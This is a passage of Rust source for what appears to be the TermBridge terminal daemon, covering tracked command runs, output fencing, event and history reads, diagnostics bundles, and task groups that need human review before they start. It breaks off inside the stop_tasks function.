//! Tracked commands, activity events, history, diagnostics and project task
//! groups (formerly apps/daemon/features.ts, removed in S2).

use std::cell::Cell;
use std::rc::Rc;
use std::time::{Duration, Instant};

use serde_json::{json, Value};
use termbridge_common::protocol::compile_user_regex;

use crate::activity::parse_event_cursor;
use crate::daemon::{Daemon, Flight};
use crate::obj;
use crate::params::{js_number_of, js_string, truthy};
use crate::registry::TerminalRow;
use crate::results::{code, code_of, fail, fail_with, fields, is_ok, message_of, ok, ok_with, Obj};
use crate::scope::normalize_path;
use crate::sessions::CreateInput;
use crate::tasks::{load_task_plan_async, task_environment, TaskPlan};
#[cfg(test)]
use crate::tasks::load_task_plan;
use crate::util::{clamp_positive_int, now_ms, utf16_len};

fn tail_str(text: &str, max: usize) -> String {
    if text.len() <= max {
        return text.to_string();
    }
    let mut start = text.len() - max;
    while start < text.len() && !text.is_char_boundary(start) {
        start += 1;
    }
    text[start..].to_string()
}

fn find_bytes(haystack: &[u8], needle: &[u8]) -> Option<usize> {
    haystack.windows(needle.len()).position(|window| window == needle)
}

/// Byte index where the run's end fence (`ESC ] 133;TermBridge;<nonce>;<run_id> BEL`) starts.
fn end_fence(text: &str, run_id: &str) -> Option<usize> {
    let prefix = "\x1b]133;TermBridge;";
    let suffix = format!(";{run_id}\x07");
    let mut from = 0;
    while let Some(at) = text[from..].find(prefix).map(|at| at + from) {
        let rest = &text[at..];
        let close = rest.find('\x07')?;
        if rest[..=close].ends_with(&suffix) {
            return Some(at);
        }
        from = at + prefix.len();
    }
    None
}

fn operation_valid(value: &Value) -> Option<&str> {
    value.as_str().filter(|v| (1..=128).contains(&v.len()) && v.bytes().all(|b| b.is_ascii_alphanumeric() || b"_.:-".contains(&b)))
}

fn history_cursor(id: &str, generation: u64, seq: u64, offset: u64) -> String {
    format!("tbh1:{id}:{generation}:{seq}:{offset}")
}

fn history_cursor_with_state(id: &str, generation: u64, seq: u64, offset: u64, state: termbridge_common::ansi::ParserState) -> String {
    let cursor = history_cursor(id, generation, seq, offset);
    if state == 0 { cursor } else { format!("{cursor}:{state}") }
}

pub fn run_finished(run: &Value) -> bool {
    !matches!(run["status"].as_str(), Some("QUEUED" | "RUNNING" | "UNCERTAIN"))
}

fn set(target: &mut Value, key: &str, value: Value) {
    if let Some(map) = target.as_object_mut() {
        map.insert(key.to_string(), value);
    }
}

/// A worker from another build than the one this daemon would start now.
/// The terminal a create started for this group: never one it reused.
fn started_terminal(created: &Value) -> Option<(String, u64)> {
    if truthy(&created["reused"]) {
        return None;
    }
    let id = created["terminal"]["id"].as_str().filter(|id| !id.is_empty())?;
    Some((id.to_string(), created["terminal"]["generation"].as_u64().unwrap_or(1)))
}

pub fn mixed_worker_build(worker: &Value, native_build_id: Option<&str>) -> bool {
    let runtime = &worker["runtime"];
    let Some(build_id) = runtime["build_id"].as_str().filter(|b| !b.is_empty()) else { return false };
    if build_id != crate::daemon::BUILD_ID {
        return true;
    }
    runtime["worker_impl"].as_str() == Some("rust") && native_build_id.is_some_and(|native| runtime["worker_build_id"].as_str().is_some_and(|b| !b.is_empty() && b != native))
}

impl Daemon {
    pub fn start_features(self: &Rc<Self>) {
        for mut group in self.registry.activity().active_groups() {
            if matches!(group["status"].as_str(), Some("STARTING" | "STOPPING")) {
                set(&mut group, "status", Value::from("NEEDS_ATTENTION"));
                set(&mut group, "error", Value::from("Daemon restarted during task orchestration. Inspect retained runs; pending commands were not replayed."));
                let _ = self.save_group(&mut group);
            }
        }
        let daemon = self.clone();
        tokio::task::spawn_local(async move {
            let mut interval = tokio::time::interval(Duration::from_millis(500));
            interval.set_missed_tick_behavior(tokio::time::MissedTickBehavior::Delay);
            interval.tick().await;
            loop {
                interval.tick().await;
                if daemon.disposed.get() {
                    break;
                }
                daemon.tick().await;
            }
        });
    }

    pub fn close_features(&self) {
        self.disposed.set(true);
        for cancelled in self.task_jobs.borrow().values() {
            cancelled.set(true);
        }
    }

    fn scoped_row(&self, id: &str, project: &str) -> Option<TerminalRow> {
        self.registry.get(id).filter(|row| row.project_root_key == normalize_path(project).key)
    }

    pub async fn run(self: &Rc<Self>, project: &str, params: &Obj, client_id: Option<&str>) -> Value {
        let id = params.get("id").map(js_string).unwrap_or_default();
        let generation = params.get("generation").map(js_number_of).unwrap_or(f64::NAN);
        let Some(row) = self.scoped_row(&id, project) else { return fail(code::NOT_FOUND, "Terminal does not exist in this project") };
        let command = params.get("command").and_then(Value::as_str);
        let operation = params.get("operation_id").and_then(operation_valid);
        let (Some(command), Some(operation)) = (command.filter(|c| !c.trim().is_empty() && c.len() <= 65536 && !c.contains('\0')), operation) else {
            return fail(code::INVALID_ARGUMENT, "run requires command (up to 64 KiB) and a stable operation_id (1–128 letters, digits, . _ : -)");
        };
        let key = normalize_path(project).key;
        if let Some(previous) = self.registry.activity().run_by_operation(&key, operation) {
            if previous["terminal_id"].as_str() != Some(id.as_str()) || previous["generation"].as_f64() != Some(generation) || previous["command"].as_str() != Some(command) {
                return fail(code::OPERATION_CONFLICT, "operation_id was already used with different command arguments");
            }
            self.sync_run(&previous).await;
            let run = self.registry.activity().run(previous["run_id"].as_str().unwrap_or("")).unwrap_or(Value::Null);
            return ok_with(obj! { "run" => run }, "Existing operation; command was not replayed");
        }
        if row.generation as f64 != generation {
            return fail(code::GENERATION_MISMATCH, "Run targeted an old generation");
        }
        if row.status != crate::state::RUNNING && row.status != crate::state::DETACHED {
            return fail(code::TERMINAL_EXITED, "Create or recreate the terminal before running a command");
        }
        let run_id = termbridge_common::paths::random_uuid();
        let run = Value::Object(obj! {
            "run_id" => run_id,
            "operation_id" => operation,
            "terminal_id" => id,
            "generation" => row.generation,
            "command" => command,
            "status" => "QUEUED",
            "created_at" => now_ms(),
            "started_at" => Value::Null,
            "ended_at" => Value::Null,
            "cwd_start" => Value::Null,
            "cwd_end" => Value::Null,
            "exit_code" => Value::Null,
            "reason" => Value::Null,
            "start_seq" => row.latest_seq + 1,
            "end_seq" => Value::Null
        });
        let stored = match self.registry.activity().reserve_run(&key, &run) {
            Ok(stored) => stored,
            Err(error) => return fail(code::INVALID_ARGUMENT, &format!("Command was not sent: could not persist its operation record: {error}")),
        };
        if stored["run_id"].as_str() != Some(run_id.as_str()) {
            self.sync_run(&stored).await;
            let current = self.registry.activity().run(stored["run_id"].as_str().unwrap_or("")).unwrap_or(Value::Null);
            return ok_with(obj! { "run" => current }, "Existing operation; command was not replayed");
        }
        let result = self.run_command(&id, row.generation, project, client_id, &run).await;
        if self.disposed.get() {
            return fail_with(code::INPUT_UNCONFIRMED, "Daemon is stopping; query the recorded operation after reconnecting", obj! { "run" => run });
        }
        if let Some(worker_run) = result.get("run").filter(|r| !r.is_null()) {
            self.registry.activity().update_run(worker_run);
        } else if !is_ok(&result) && (code_of(&result) == code::RUN_BUSY || code_of(&result) == code::CONTROL_CONFLICT) {
            self.registry.activity().forget_reservation(&run_id);
            return result;
        } else if !is_ok(&result) {
            let uncertain = code_of(&result) == code::INPUT_UNCONFIRMED;
            let mut failed = run.clone();
            set(&mut failed, "status", Value::from(if uncertain { "UNCERTAIN" } else { "REJECTED" }));
            set(&mut failed, "reason", Value::from(message_of(&result)));
            set(&mut failed, "ended_at", if uncertain { Value::Null } else { Value::from(now_ms()) });
            self.registry.activity().update_run(&failed);
        }
        let saved = self.registry.activity().run(&run_id).unwrap_or(Value::Null);
        if is_ok(&result) {
            return ok_with(obj! { "run" => saved }, "Command accepted; use wait_run for its result");
        }
        let mut map = fields(result);
        map.insert("run".into(), saved);
        Value::Object(map)
    }

    pub async fn wait_run(self: &Rc<Self>, project: &str, run_id: &str, timeout: f64) -> Value {
        let run = self.registry.activity().run(run_id);
        let Some(run) = run.filter(|run| self.scoped_row(run["terminal_id"].as_str().unwrap_or(""), project).is_some()) else {
            return fail(code::NOT_FOUND, "Run does not exist in this project");
        };
        let _ = run;
        let deadline = Instant::now() + Duration::from_millis(crate::util::clamp_number(Some(timeout), 5000, 30000, 0));
        loop {
            let notify = self.run_waiters.borrow_mut().entry(run_id.to_string()).or_insert_with(|| Rc::new(tokio::sync::Notify::new())).clone();
            let changed = notify.notified();
            tokio::pin!(changed);
            changed.as_mut().enable();
            if let Some(current) = self.registry.activity().run(run_id) {
                self.sync_run(&current).await;
            }
            let current = self.registry.activity().run(run_id).unwrap_or(Value::Null);
            let finished = run_finished(&current);
            let done = finished || self.disposed.get() || Instant::now() >= deadline;
            if !done {
                let _ = tokio::time::timeout(Duration::from_millis(75), changed).await;
            }
            if Rc::strong_count(&notify) <= 2 {
                self.run_waiters.borrow_mut().remove(run_id);
            }
            if finished {
                let (output, output_truncated, output_cursor) = self.run_output(&current).await;
                return ok(obj! {
                    "run" => current,
                    "finished" => true,
                    "output_cursor" => output_cursor,
                    "output" => output,
                    "output_truncated" => output_truncated
                });
            }
            if done {
                return ok_with(obj! { "run" => current, "finished" => false }, "Run is still active");
            }
        }
    }

    /// Plain output of one run, keeping only the tail. The worker prints a
    /// start fence after the echoed command line and an end fence when the
    /// command returns; the text between them is the run's own output. A run
    /// from an older worker has no start fence and starts at `start_seq`.
    /// `output_cursor` still addresses `start_seq` for paging from the start.
    async fn run_output(self: &Rc<Self>, run: &Value) -> (String, bool, String) {
        const TAIL: usize = 8 * 1024;
        const RAW_LIMIT: usize = 256 * 1024;
        let id = run["terminal_id"].as_str().unwrap_or("");
        let run_id = run["run_id"].as_str().unwrap_or("");
        let generation = run["generation"].as_u64().unwrap_or(1).max(1);
        let start_seq = run["start_seq"].as_u64().unwrap_or(1).max(1);
        let end_seq = run["end_seq"].as_u64();
        let origin = crate::read_format::encode_cursor(id, generation, start_seq, 0);
        let Some(row) = self.registry.get(id) else { return (String::new(), true, origin) };
        let start_fence = format!(";{run_id};start\x07");
        let mut raw: Vec<u8> = Vec::new();
        let mut located = false;
        let mut dropped = false;
        let (mut seq, mut offset) = (start_seq, 0u64);
        for _ in 0..512 {
            let Ok(slice) = self.raw_slice(&row, generation, seq, offset, 256 * 1024, 5000, Some(5000)).await else {
                dropped = true;
                break;
            };
            dropped |= slice.gap;
            let mut past_end = false;
            for event in &slice.events {
                if end_seq.is_some_and(|end| event.seq > end) {
                    past_end = true;
                    break;
                }
                raw.extend_from_slice(&event.bytes);
            }
            if !located {
                if let Some(at) = find_bytes(&raw, start_fence.as_bytes()) {
                    raw.drain(..at + start_fence.len());
                    located = true;
                }
            }
            if raw.len() > RAW_LIMIT {
                raw.drain(..raw.len() - RAW_LIMIT);
                located = true;
                dropped = true;
            }
            if past_end || !slice.truncated || (slice.next_seq == seq && slice.next_offset.unwrap_or(0) == offset) {
                break;
            }
            seq = slice.next_seq;
            offset = slice.next_offset.unwrap_or(0);
        }
        let mut text = String::from_utf8_lossy(&raw).into_owned();
        if let Some(end) = end_fence(&text, run_id) {
            text.truncate(end);
        }
        let cols = crate::disk::read_screen_checkpoint(id, generation).and_then(|snap| snap["cols"].as_u64()).map(|cols| cols as usize);
        // The run's output starts after its start fence, past its echo line.
        let plain = termbridge_common::ansi::to_plain(&text, cols, None);
        let plain = plain.trim_start_matches('\n');
        if plain.len() > TAIL {
            return (tail_str(plain, TAIL), true, origin);
        }
        (plain.to_string(), dropped, origin)
    }

    pub fn list_runs(&self, project: &str, params: &Obj) -> Value {
        let id = params.get("id").filter(|v| truthy(v)).map(js_string);
        if let Some(id) = &id {
            if self.scoped_row(id, project).is_none() {
                return fail(code::NOT_FOUND, "Terminal does not exist in this project");
            }
        }
        let generation = params.get("generation").filter(|v| truthy(v)).map(js_number_of);
        let limit = clamp_positive_int(params.get("limit"), 50, 200, 1) as i64;
        let key = normalize_path(project).key;
        let runs = match generation {
            Some(g) if g.is_nan() => Vec::new(),
            Some(g) => self.registry.activity().runs(&key, id.as_deref(), Some(g as i64), limit),
            None => self.registry.activity().runs(&key, id.as_deref(), None, limit),
        };
        ok(obj! { "runs" => runs })
    }

    pub async fn sync_run(self: &Rc<Self>, run: &Value) {
        let run_id = run["run_id"].as_str().unwrap_or("").to_string();
        let terminal_id = run["terminal_id"].as_str().unwrap_or("").to_string();
        let generation = run["generation"].as_u64().unwrap_or(0);
        let memory = self.registry.activity().run(&run_id).unwrap_or_else(|| run.clone());
        if let Some(saved) = crate::disk::read_saved_run(&terminal_id, generation, &run_id) {
            if !(run_finished(&memory) && !run_finished(&saved)) {
                self.registry.activity().update_run(&saved);
            }
        }
        let Some(current) = self.registry.activity().run(&run_id) else { return };
        if run_finished(&current) {
            return;
        }
        let row = self.registry.get(&terminal_id);
        let alive = self.worker_alive(&terminal_id, Some(generation));
        let ended = match &row {
            None => true,
            Some(row) => row.generation != generation || [crate::state::EXITED, crate::state::LOST, crate::state::DELETED].contains(&row.status.as_str()),
        };
        if !alive && ended {
            let mut interrupted = current.clone();
            set(&mut interrupted, "status", Value::from("INTERRUPTED"));
            set(&mut interrupted, "ended_at", Value::from(now_ms()));
            set(&mut interrupted, "exit_code", Value::Null);
            set(&mut interrupted, "reason", Value::from("worker_or_generation_ended"));
            self.registry.activity().update_run(&interrupted);
        }
    }

    pub async fn events(self: &Rc<Self>, project: &str, params: &Obj) -> Value {
        let key = normalize_path(project).key;
        let mut cursor = params.get("cursor").and_then(Value::as_str).map(str::to_string);
        if params.get("from_now") == Some(&Value::Bool(true)) && cursor.as_deref().is_none_or(str::is_empty) {
            cursor = Some(self.registry.activity().latest_event_cursor(&key));
        }
        let after = match parse_event_cursor(&key, cursor.as_deref()) {
            Ok(after) => after,
            Err(error) => return fail(code::INVALID_CURSOR, &error),
        };
        let timeout = clamp_positive_int(params.get("timeout_ms"), 0, 30000, 0);
        let limit = clamp_positive_int(params.get("limit"), 100, 500, 1) as i64;
        let deadline = Instant::now() + Duration::from_millis(timeout);
        loop {
            let page = self.registry.activity().events(&key, after, limit);
            let has_events = page["events"].as_array().is_some_and(|e| !e.is_empty());
            let gap = page["gap"].as_bool() == Some(true);
            if has_events || gap || self.disposed.get() || Instant::now() >= deadline {
                return ok_with(page, if gap { "Some events expired; continue from next_cursor" } else { "ok" });
            }
            let wait = deadline.saturating_duration_since(Instant::now()).min(Duration::from_millis(200)).max(Duration::from_millis(1));
            tokio::time::sleep(wait).await;
        }
    }

    pub fn history(&self, project: &str, id: &str) -> Value {
        let Some(row) = self.scoped_row(id, project) else { return fail(code::NOT_FOUND, "Terminal does not exist in this project") };
        let generations: Vec<Value> = self
            .registry
            .generations(id)
            .into_iter()
            .map(|mut entry| {
                let generation = entry.get("generation").and_then(Value::as_u64).unwrap_or(0);
                entry.insert("logs_available".into(), Value::Bool(crate::disk::logs_available(id, generation)));
                entry.insert("cursor".into(), Value::from(history_cursor(id, generation, 1, 0)));
                Value::Object(entry)
            })
            .collect();
        ok(obj! { "terminal_id" => id, "deleted" => row.status == crate::state::DELETED, "generations" => generations })
    }

    pub async fn history_read(self: &Rc<Self>, project: &str, params: &Obj, search: bool) -> Value {
        let mut id = params.get("id").map(js_string).unwrap_or_default();
        let mut generation = params.get("generation").map(js_number_of).unwrap_or(f64::NAN);
        let (mut seq, mut offset) = (1f64, 0f64);
        let mut ansi_state = 0;
        if let Some(cursor) = params.get("cursor").filter(|v| truthy(v)) {
            let text = js_string(cursor);
            let parts: Vec<&str> = text.split(':').collect();
            let digits = |s: &str| !s.is_empty() && s.bytes().all(|b| b.is_ascii_digit());
            let valid = (parts.len() == 5 || parts.len() == 6) && parts[0] == "tbh1" && !parts[1].is_empty() && parts[1].bytes().all(|b| b.is_ascii_alphanumeric() || b == b'-') && digits(parts[2]) && digits(parts[3]) && digits(parts[4]);
            if !valid {
                return fail(code::INVALID_CURSOR, "Expected a history cursor from terminal.history or history_read");
            }
            if parts.len() == 6 {
                let Some(state) = parts[5].parse::<termbridge_common::ansi::ParserState>().ok().filter(|s| termbridge_common::ansi::AnsiStripper::from_state(*s).is_some()) else { return fail(code::INVALID_CURSOR, "Invalid terminal parser state") };
                ansi_state = state;
            }
            let cursor_generation: f64 = parts[2].parse().unwrap_or(f64::NAN);
            let id_conflict = params.get("id").is_some_and(|v| truthy(v) && v.as_str() != Some(parts[1]));
            let generation_conflict = params.get("generation").is_some_and(|v| truthy(v) && js_number_of(v) != cursor_generation);
            if id_conflict || generation_conflict {
                return fail(code::INVALID_CURSOR, "Cursor does not match the requested terminal generation");
            }
            id = parts[1].to_string();
            generation = cursor_generation;
            seq = parts[3].parse().unwrap_or(f64::NAN);
            offset = parts[4].parse().unwrap_or(f64::NAN);
        }
        let safe = |n: f64, min: f64| n.is_finite() && n.fract() == 0.0 && n.abs() <= 9_007_199_254_740_991.0 && n >= min;
        if !safe(generation, 1.0) || !safe(seq, 1.0) || !safe(offset, 0.0) {
            return fail(code::INVALID_ARGUMENT, "Invalid generation or history cursor");
        }
        let (generation, seq, offset) = (generation as u64, seq as u64, offset as u64);
        let known = self.scoped_row(&id, project).is_some() && self.registry.generations(&id).iter().any(|entry| entry.get("generation").and_then(Value::as_u64) == Some(generation));
        if !known {
            return fail(code::NOT_FOUND, "Generation does not exist in this project");
        }
        if search {
            let query = params.get("query").map(js_string).unwrap_or_default();
            if query.is_empty() || utf16_len(&query) > 4096 {
                return fail(code::INVALID_ARGUMENT, "Search requires a query up to 4096 characters");
            }
            let regex = if params.get("regex") == Some(&Value::Bool(true)) {
                match compile_user_regex(&query) {
                    Ok(re) => Some(re),
                    Err(error) => return fail(code::SEARCH_FAILED, &error),
                }
            } else {
                None
            };
            let max_hits = clamp_positive_int(params.get("max_hits"), 20, termbridge_common::contract::MAX_SEARCH_HITS, 1);
            return match crate::journal::search(crate::layout::log_dir_for(&id, generation), query, regex, max_hits as usize).await {
                Ok(Some(hits)) => ok(obj! { "id" => id, "generation" => generation, "hits" => hits }),
                Ok(None) => fail(code::NOT_FOUND, "Logs were not retained for this generation"),
                Err(error) => fail(code::SEARCH_FAILED, &error),
            };
        }
        let max_bytes = clamp_positive_int(params.get("max_bytes"), 32 * 1024, termbridge_common::contract::MAX_READ_BYTES, 1);
        let max_lines = clamp_positive_int(params.get("max_lines"), 200, termbridge_common::contract::MAX_READ_LINES, 1);
        let slice = match crate::journal::read(crate::layout::log_dir_for(&id, generation), move |store, _| Ok(store.read(seq, offset, max_bytes, max_lines))).await {
            Ok(Some(slice)) => slice,
            Ok(None) => return fail(code::NOT_FOUND, "Logs were not retained for this generation"),
            Err(error) => return fail(code::WORKER_UNREACHABLE, &error),
        };
        if let Some(required) = slice.required_bytes.filter(|r| *r > 0) {
            return fail_with(
                code::READ_LIMIT_TOO_SMALL,
                "max_bytes cannot hold the next UTF-8 character",
                obj! {
                    "required_bytes" => required,
                    "next_cursor" => history_cursor_with_state(&id, generation, slice.next_seq, slice.next_offset, ansi_state),
                    "gap" => slice.gap,
                    "truncated" => slice.truncated,
                    "oldest_seq" => slice.oldest_seq,
                    "latest_seq" => slice.latest_seq
                },
            );
        }
        let raw_bytes: Vec<u8> = slice.events.iter().flat_map(|e| e.bytes.iter().copied()).collect();
        let raw = String::from_utf8_lossy(&raw_bytes).into_owned();
        let format = params.get("format").and_then(Value::as_str);
        let echo_nonce = termbridge_common::store::read_echo_nonce(&crate::layout::log_dir_for(&id, generation));
        let mut parser = termbridge_common::ansi::AnsiStripper::from_state(if slice.gap { 0 } else { ansi_state }).unwrap_or_default().with_echo_nonce(echo_nonce.as_deref());
        let plain = parser.push(&raw);
        let mut result = obj! { "id" => id, "generation" => generation, "content" => if format == Some("ansi") { raw.clone() } else { plain } };
        if format == Some("events") {
            let events: Vec<Value> = slice.events.iter().map(|e| Value::Object(obj! { "seq" => e.seq, "ts" => e.ts, "data" => String::from_utf8_lossy(&e.bytes).into_owned() })).collect();
            result.insert("events".into(), Value::Array(events));
        }
        result.insert("next_cursor".into(), Value::from(history_cursor_with_state(&id, generation, slice.next_seq, slice.next_offset, parser.state())));
        result.insert("gap".into(), Value::Bool(slice.gap));
        result.insert("truncated".into(), Value::Bool(slice.truncated));
        result.insert("oldest_seq".into(), Value::from(slice.oldest_seq));
        result.insert("latest_seq".into(), Value::from(slice.latest_seq));
        result.insert("done".into(), Value::Bool(!slice.truncated && slice.next_seq > slice.latest_seq));
        ok(result)
    }

    pub async fn diagnostics(self: &Rc<Self>, project: &str, bundle: bool) -> Value {
        let _ = crate::config::load();
        let normalized = normalize_path(project);
        let key = normalized.key.clone();
        let rows = self.registry.list_by_project(&key);
        let fingerprint = format!("{key}:{}", rows.iter().map(|row| format!("{}:{}:{}", row.id, row.generation, row.status)).collect::<Vec<_>>().join(","));
        if !bundle {
            if let Some((at, cached_key, data)) = self.diagnostics_cache.borrow().as_ref() {
                if *cached_key == fingerprint && now_ms().saturating_sub(*at) < 1000 {
                    return data.clone();
                }
            }
        }
        let native_build_id = crate::spawn::native_worker_build_id().await;
        let mut terminals: Vec<Value> = Vec::new();
        for chunk in rows.chunks(8) {
            let handles: Vec<_> = chunk
                .iter()
                .map(|row| {
                    let daemon = self.clone();
                    let id = row.id.clone();
                    tokio::task::spawn_local(async move { daemon.read_worker_details(&id, 1500).await })
                })
                .collect();
            for (row, handle) in chunk.iter().zip(handles) {
                let worker = handle.await.ok().flatten().unwrap_or(Value::Null);
                let reconnect = self.connection_diagnostics(&row.id);
                terminals.push(Value::Object(obj! {
                    "id" => row.id,
                    "name" => row.name,
                    "generation" => row.generation,
                    "status" => row.status,
                    "reachable" => self.has_live(&row.id),
                    "attach_clients" => self.listener_count(&row.id),
                    "exit_code" => row.exit_code,
                    "exit_signal" => row.exit_signal,
                    "termination_reason" => row.termination_reason,
                    "output_complete" => row.output_complete.map(|v| v != 0),
                    "unpersisted_bytes" => row.unpersisted_bytes,
                    "reconnect_attempts" => reconnect.attempts,
                    "reconnect_failures" => reconnect.consecutive_failures,
                    "reconnect_refusal" => reconnect.last_refusal,
                    "last_error" => reconnect.last_error,
                    "last_error_at" => reconnect.last_error_at,
                    "last_connected_at" => reconnect.last_connected_at,
                    "worker" => worker
                }));
            }
        }
        let mixed = terminals.iter().any(|entry| mixed_worker_build(&entry["worker"], native_build_id.as_deref()));
        let unknown = terminals.iter().any(|entry| matches!(entry["status"].as_str(), Some("RUNNING" | "DETACHED")) && entry["worker"]["runtime"]["build_id"].as_str().is_none_or(str::is_empty));
        let activity = self.registry.activity();
        let data = ok(obj! {
            "project_root" => normalized.display,
            "runtime" => crate::daemon::runtime(),
            "generated_at" => now_ms(),
            "configuration_valid" => crate::config::load_error().is_none(),
            "configuration_error" => crate::config::load_error(),
            "configuration_warnings" => crate::config::clamp_warnings(),
            "config_path" => crate::layout::config_path().display().to_string(),
            "audit" => self.registry.audit_status(),
            "native_snapshot" => json!({ "sampled_at": null, "stale": true, "consecutive_failures": 0, "last_failure_at": null }),
            "terminals" => terminals.clone(),
            "history_terminals" => self.registry.history_terminals(&key),
            "mixed_builds" => mixed,
            "unknown_builds" => unknown,
            "runs" => activity.runs(&key, None, None, 30),
            "groups" => activity.groups(Some(&key)),
            "event_cursor" => activity.latest_event_cursor(&key)
        });
        *self.diagnostics_cache.borrow_mut() = Some((now_ms(), fingerprint, data.clone()));
        if !bundle {
            return data;
        }
        let terminals: Vec<Value> = terminals
            .iter()
            .map(|entry| {
                let worker = &entry["worker"];
                let worker_view = if worker.is_object() {
                    let mut view = Obj::new();
                    for field in ["runtime", "pending_bytes", "output_dropped_bytes", "persistence_state", "latest_seq", "memory_bytes"] {
                        if let Some(value) = worker.get(field) {
                            view.insert(field.into(), value.clone());
                        }
                    }
                    Value::Object(view)
                } else {
                    Value::Null
                };
                Value::Object(obj! {
                    "id" => entry["id"].clone(),
                    "generation" => entry["generation"].clone(),
                    "status" => entry["status"].clone(),
                    "reachable" => entry["reachable"].clone(),
                    "exit_code" => entry["exit_code"].clone(),
                    "exit_signal" => entry["exit_signal"].clone(),
                    "output_complete" => entry["output_complete"].clone(),
                    "unpersisted_bytes" => entry["unpersisted_bytes"].clone(),
                    "reconnect_attempts" => entry["reconnect_attempts"].clone(),
                    "last_error_at" => entry["last_error_at"].clone(),
                    "worker" => worker_view
                })
            })
            .collect();
        ok(obj! {
            "format" => "termbridge-diagnostics-v1",
            "runtime" => crate::daemon::runtime(),
            "generated_at" => now_ms(),
            "mixed_builds" => mixed,
            "unknown_builds" => unknown,
            "omitted" => ["commands", "output", "environment", "paths", "names", "tokens", "raw_errors"],
            "terminals" => terminals
        })
    }

    // ---- task groups ---------------------------------------------------------------

    fn selection(params: &Obj) -> (Option<String>, Option<Vec<String>>) {
        let group = params.get("group").and_then(Value::as_str).map(str::to_string);
        let tasks = params.get("tasks").and_then(Value::as_array).map(|items| items.iter().map(js_string).collect());
        (group, tasks)
    }

    pub async fn task_plan(&self, project: &str, params: &Obj) -> Value {
        let (group, tasks) = Self::selection(params);
        match load_task_plan_async(project, group, tasks).await {
            Ok(plan) => ok(obj! { "plan" => plan.masked_json() }),
            Err(error) => fail(code::INVALID_ARGUMENT, &error),
        }
    }

    /// The plan is read on a blocking thread; the rest of the start is synchronous.
    pub async fn start_tasks(self: &Rc<Self>, project: &str, params: &Obj) -> Value {
        if let Err(refusal) = self.config_checked() {
            return refusal;
        }
        let (group, tasks) = Self::selection(params);
        let plan = load_task_plan_async(project, group, tasks).await;
        self.start_tasks_with_plan(project, params, plan)
    }

    pub fn start_tasks_with_plan(self: &Rc<Self>, project: &str, params: &Obj, plan: Result<TaskPlan, String>) -> Value {
        let Some(operation) = params.get("operation_id").and_then(operation_valid).map(str::to_string) else {
            return fail(code::INVALID_ARGUMENT, "tasks.start requires a stable operation_id");
        };
        let key = normalize_path(project).key;
        let plan = match plan {
            Ok(plan) => plan,
            Err(error) => return fail(code::INVALID_ARGUMENT, &error),
        };
        if let Some(previous) = self.registry.activity().group_by_operation(&key, &operation) {
            if let Some(failed) = previous["group_id"].as_str().and_then(|id| self.task_group_failures.borrow().get(id).cloned()) {
                return fail_with(code::RESOURCE_EXHAUSTED, "Task group persistence failed; inspect the existing group before retrying", obj! { "group" => failed });
            }
            let same_selection = previous["selection"] == json!(plan.order);
            if previous["plan_digest"].as_str() == Some(plan.digest.as_str()) && same_selection {
                return ok_with(obj! { "group" => previous }, "Existing task operation; nothing replayed");
            }
            return fail(code::OPERATION_CONFLICT, "operation_id was used with a different task plan");
        }
        if !crate::tasks::plan_trusted(&plan) {
            let trust = format!("termbridge tasks trust --project {}", termbridge_common::runs::quote_posix(&plan.project_root));
            return fail_with(
                code::AUTH_SCOPE_DENIED,
                &format!("{} has not been reviewed. Its commands run outside any sandbox, so a person must review them first: ask the user to run `{trust}` in their own terminal. Do not run it for them.", plan.file),
                obj! { "file" => plan.file, "digest" => plan.digest, "trust_command" => trust },
            );
        }
        let mut environments = Vec::new();
        for name in &plan.order {
            match task_environment(&plan.tasks[name]) {
                Ok(env) => environments.push(env),
                Err(error) => return fail(code::INVALID_ARGUMENT, &error),
            }
        }
        let now = now_ms();
        let entries: Vec<Value> = plan.order.iter().map(|name| json!({ "name": name, "type": plan.tasks[name].kind, "terminal_id": null, "generation": null, "run_id": null, "status": "PENDING", "error": null })).collect();
        let mut group = Value::Object(obj! {
            "group_id" => termbridge_common::paths::random_uuid(),
            "operation_id" => operation,
            "project_root" => plan.project_root,
            "project_key" => key,
            "created_at" => now,
            "updated_at" => now,
            "status" => "STARTING",
            "plan_digest" => plan.digest,
            "selection" => plan.order,
            "tasks" => entries,
            "error" => Value::Null
        });
        // The orchestration's synchronous first step, visible in the reply as it is from the TypeScript daemon.
        if !plan.order.is_empty() && !self.disposed.get() {
            set(&mut group["tasks"][0], "status", Value::from("STARTING"));
        }
        if let Err(error) = self.save_group(&mut group) {
            return fail(code::RESOURCE_EXHAUSTED, &error);
        }
        let group_id = group["group_id"].as_str().unwrap_or("").to_string();
        let cancelled = Rc::new(Cell::new(false));
        let done = Flight::new();
        self.task_jobs.borrow_mut().insert(group_id.clone(), cancelled.clone());
        self.task_done.borrow_mut().insert(group_id.clone(), done.clone());
        let daemon = self.clone();
        let accepted = group.clone();
        tokio::task::spawn_local(async move {
            daemon.execute_tasks(plan, group, environments, cancelled).await;
            daemon.task_jobs.borrow_mut().remove(&group_id);
            daemon.task_done.borrow_mut().remove(&group_id);
            done.finish(());
        });
        ok_with(obj! { "group" => accepted }, "Task group accepted; inspect tasks.status for readiness")
    }

    pub fn task_status(&self, project: &str, group_id: Option<&str>) -> Value {
        let key = normalize_path(project).key;
        match group_id {
            Some(group_id) => match self.task_group_failures.borrow().get(group_id).cloned().or_else(|| self.registry.activity().group(group_id)).filter(|g| g["project_key"].as_str() == Some(key.as_str())) {
                Some(group) => ok(obj! { "group" => group }),
                None => fail(code::NOT_FOUND, "Task group does not exist in this project"),
            },
            None => {
                let groups: Vec<Value> = self.registry.activity().groups(Some(&key)).into_iter().map(|group| {
                    group["group_id"].as_str().and_then(|id| self.task_group_failures.borrow().get(id).cloned()).unwrap_or(group)
                }).collect();
                ok(obj! { "groups" => groups })
            }
        }
    }

    pub async fn stop_tasks(self: &Rc<Self>, project: &str, group_id: &str) -> Value {
        let key = normalize_path(project).key;
        let Some(group) = self.task_group_failures.borrow().get(group_id).cloned().or_else(|| self.registry.activity().group(group_id)).filter(|g| g["project_key"].as_str() == Some(key.as_str())) else {
            return fail(code::NOT_FOUND, "Task group does not exist in this project");
        };
        if group["status"].as_str() == Some("STOPPED") {
            return ok(obj! { "group" => group });
        }
        let job = self.task_jobs.borrow().get(group_id).cloned();
        if let Some(cancelled) = job {
            cancelled.set(true);
            let done = self.task_done.borrow().get(group_id).cloned();
            if let Some(done) = done {
                done.wait().await;
            }
        }
        let mut fresh = self.task_group_failures.borrow().get(group_id).cloned().or_else(|| self.registry.activity().group(group_id)).unwrap_or(group);
        set(&mut fresh, "status", Value::from("STOPPING"));
        // Stopping remains possible during a storage failure.
